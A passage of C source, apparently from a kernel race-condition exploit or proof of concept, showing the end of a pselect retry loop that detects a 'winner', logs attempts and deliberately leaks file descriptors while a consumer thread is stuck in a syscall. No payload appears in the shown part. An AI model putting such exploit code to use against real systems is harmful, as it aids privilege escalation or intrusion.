    calls = atomic_load(&consumer_calls);
    success = atomic_load(&consumer_success);
    pr_info("pselect returned attempt=%d/%d ret=%d errno=%d calls=%d "
            "success=%d delay=%d\n",
            attempt, attempts, ret, saved_errno, calls, success, delay_usec);

    if (calls > 0 && success > 0) {
      route_last_step = 0;
      route_last_errno = 0;
      winner = 1;
    } else {
      route_last_step = 33;
      route_last_errno = saved_errno;
    }

    /* open_selected_fds only closes its own F_DUPFD copy */
    if (consumer_stuck) {
      /* stuck in sched_setattr or futex, closing would reclaim objects its
       * syscall still uses, leak and let process exit reclaim them */
      route_last_step = 34;
      pr_warning("pselect consumer still inflight, leaking route fds\n");
      leak_fds = 1;
      break;
    }
    if (block_fd != pipefd[0]) {
      close(block_fd);
    }

    if (winner) {
      break;
    }
  }

  if (!leak_fds) {
    close(pipefd[0]);
    close(pipefd[1]);
  }

  pr_info("pselect route done calls=%d success=%d step=%d errno=%d\n",
          calls, success, route_last_step, route_last_errno);
}

